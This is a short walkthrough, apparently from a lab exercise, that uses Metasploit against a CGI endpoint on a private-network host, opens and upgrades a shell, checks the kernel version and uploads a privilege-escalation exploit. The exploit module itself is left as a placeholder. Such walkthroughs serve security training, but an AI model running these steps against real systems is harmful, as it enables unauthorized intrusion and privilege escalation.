# Step-by-Step

**Start metasploit:** `msfconsole`

**Set Exploit:** `use exploit/path/to/exploit`

**Show available options:** `options`

**You must set RHOSTS:** `set RHOSTS 10.0.5.23`

**Set TARGETURI** (this is how you want to exploit): `set TARGETURI /cgi-bin/status`

**Set your local port:** `set LPORT 443`

**Now exploit 😈:** `exploit` 

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/772f9985-2abe-47b8-8577-abbdf04a185d" />

- Open shell: `shell`

**IF YOU CANNOT SEE THE SHELL RUN THIS COMMAND:** `python -c 'import pty; pty.spawn("/bin/bash")'`

Run `uname -a` to see what Linux kernel version is running.

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/2328e34a-55d6-4714-8a2e-8149376f17a7" />

Now we can find the exploit to use:

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/158d4622-3564-45b2-8311-31b3525ceb30" />

Now upload the file within metasploit:

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/7a840d37-1a01-4c49-adcb-d401ebe998d5" />

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/28f69630-cee6-4891-8f43-5a5aed14870f" />

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/d68d5430-dd51-4fc8-94f7-a33017aa799e" />
